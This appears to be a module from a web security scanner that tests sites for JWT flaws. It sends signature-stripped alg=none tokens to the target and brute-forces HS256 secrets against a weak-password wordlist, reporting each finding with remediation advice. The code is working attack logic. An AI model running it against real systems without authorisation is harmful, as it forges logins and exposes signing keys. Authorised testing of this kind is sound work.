import re
import json
import base64
import hmac
import hashlib
from core.requestor import Requestor
from core.utils import logger

class JWTAttacker:
    def __init__(self, url):
        self.url = url
        self.requestor = Requestor()
        self.vulnerabilities = []
        self.exploit_mode = False
        self.waf_detected = False
        
        # Wordlist for HMAC offline cracking
        self.weak_secrets = [
            "secret", "123456", "password", "admin", "admin123",
            "root", "test", "qwerty", "secretkey", "supersecret",
            "jwtsecret", "appsecret", "dev", "staging", "prod"
        ]

    def _pad_b64(self, b64_string):
        """Add padding to a base64 string if necessary."""
        return b64_string + "=" * (-len(b64_string) % 4)

    def _decode_jwt(self, jwt_token):
        """Attempts to decode the header and payload of a JWT."""
        try:
            parts = jwt_token.split(".")
            if len(parts) != 3:
                return None, None
                
            header_json = base64.urlsafe_b64decode(self._pad_b64(parts[0])).decode()
            payload_json = base64.urlsafe_b64decode(self._pad_b64(parts[1])).decode()
            
            return json.loads(header_json), json.loads(payload_json)
        except Exception:
            return None, None

    def _check_alg_none(self, jwt_token, target_url):
        """Tests if the server accepts tokens with alg=None (Signature Stripping)."""
        parts = jwt_token.split(".")
        if len(parts) != 3: return
        
        # Modify header to use alg=none
        header, payload = self._decode_jwt(jwt_token)
        if not header: return
        
        header["alg"] = "none"
        new_header_b64 = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().rstrip("=")
        
        # Forgive me for not escalating privileges here (requires context on payload schema)
        # We just strip the signature
        stripped_jwt = f"{new_header_b64}.{parts[1]}."
        
        # We test if the server throws an error when we give it a stripped token
        headers = {"Authorization": f"Bearer {stripped_jwt}", "Cookie": f"token={stripped_jwt}; jwt={stripped_jwt}"}
        response = self.requestor.get(target_url, headers=headers)
        
        if response and response.status_code in [200, 201]:
            # This is a strong indicator of a bypass if the endpoint normally requires auth
            return stripped_jwt
        return None

    def _crack_hmac(self, jwt_token):
        """Attempts an offline dictionary attack against a JWT signed with HS256."""
        parts = jwt_token.split(".")
        if len(parts) != 3: return None
        
        header, _ = self._decode_jwt(jwt_token)
        if not header or header.get("alg") != "HS256":
            return None
            
        header_payload = f"{parts[0]}.{parts[1]}"
        target_signature = parts[2]
        
        for secret in self.weak_secrets:
            # Generate the HMAC
            signature = hmac.new(
                key=secret.encode(),
                msg=header_payload.encode(),
                digestmod=hashlib.sha256
            ).digest()
            
            # Base64 URL encode it
            b64_signature = base64.urlsafe_b64encode(signature).decode().rstrip("=")
            
            if b64_signature == target_signature:
                return secret
                
        return None

    def run(self):
        logger.info(f"Testing for JWT (JSON Web Token) Vulnerabilities on {self.url}")
        
        # 1. Probe the endpoint
        response = self.requestor.get(self.url)
        if not response:
            return []
            
        # 2. Extract potential JWTs from Cookies, Headers, or Body
        found_jwts = []
        
        # Look in cookies
        for cookie_val in response.cookies.values():
            if cookie_val.count('.') == 2 and cookie_val.startswith('ey'):
                found_jwts.append(cookie_val)
                
        # Look in response body (Regex for generic JWT: eyJ[...])
        body_jwts = re.findall(r"(eyJ[a-zA-Z0-9_=]+(?:\.[a-zA-Z0-9_=]+){2})", response.text)
        found_jwts.extend(body_jwts)
        
        # Deduplicate
        found_jwts = list(set(found_jwts))
        
        if not found_jwts:
            return []
            
        logger.info(f"[*] Found {len(found_jwts)} potential JSON Web Tokens. Commencing cryptanalysis...")
        
        for index, token in enumerate(found_jwts):
            header, payload = self._decode_jwt(token)
            if not header: continue
            
            logger.info(f"    [Token {index}] Algorithm: {header.get('alg', 'Unknown')}")
            
            # ATTACK: None Algorithm Bypass
            stripped_token = self._check_alg_none(token, self.url)
            if stripped_token:
                logger.success(f"[!!!] CRITICAL: JWT Signature Bypass (alg=none) successful on {self.url}!")
                
                result_dict = {
                    "type": "Broken Authentication (JWT alg=none bypass)",
                    "url": self.url,
                    "severity": "Critical",
                    "risk_name": "JWT Signature Stripping",
                    "impact": "An attacker can forge administrative tokens by setting the algorithm to 'none', completely bypassing authentication.",
                    "evidence": f"Original Algorithm: {header.get('alg')}. Stripped Token accepted by server.",
                    "confidence": "High",
                    "solution": [
                        "Enforce strict algorithm verification on the backend (e.g., explicitly require 'HS256' or 'RS256').",
                        "Reject tokens containing 'none' as the algorithm."
                    ]
                }
                
                if self.exploit_mode:
                    result_dict["exploit_proof"] = f"Forged JWT Payload successfully accepted:\n{stripped_token}"
                    
                self.vulnerabilities.append(result_dict)
                
            # ATTACK: Offline HMAC Cracking (Brute Force)
            if header.get("alg") == "HS256":
                cracked_secret = self._crack_hmac(token)
                if cracked_secret:
                    logger.success(f"[!!!] CRITICAL: JWT HMAC Secret Cracked offline! Secret: '{cracked_secret}'")
                    
                    result_dict = {
                        "type": "Broken Authentication (Weak JWT Secret)",
                        "url": self.url,
                        "severity": "Critical",
                        "risk_name": "Weak JWT Signing Key",
                        "impact": "The server's private signing key was cracked. An attacker can now cryptographically forge valid tokens for any user (including admins).",
                        "evidence": f"HMAC-SHA256 Weak Secret discovered via offline dictionary attack.",
                        "confidence": "High",
                        "solution": [
                            "Use a cryptographically strong, random secret key for HMAC (at least 256 bits/32 bytes).",
                            "Consider switching to asymmetric encryption (RS256/ES256) where the private key never leaves the signing server."
                        ]
                    }
                    
                    if self.exploit_mode:
                        result_dict["exploit_proof"] = f"Found Cryptographic Key: {cracked_secret}"
                        
                    self.vulnerabilities.append(result_dict)
                else:
                    logger.info(f"    [Token {index}] Offline dictionary attack failed. Secret appears strong.")
                    
        return self.vulnerabilities
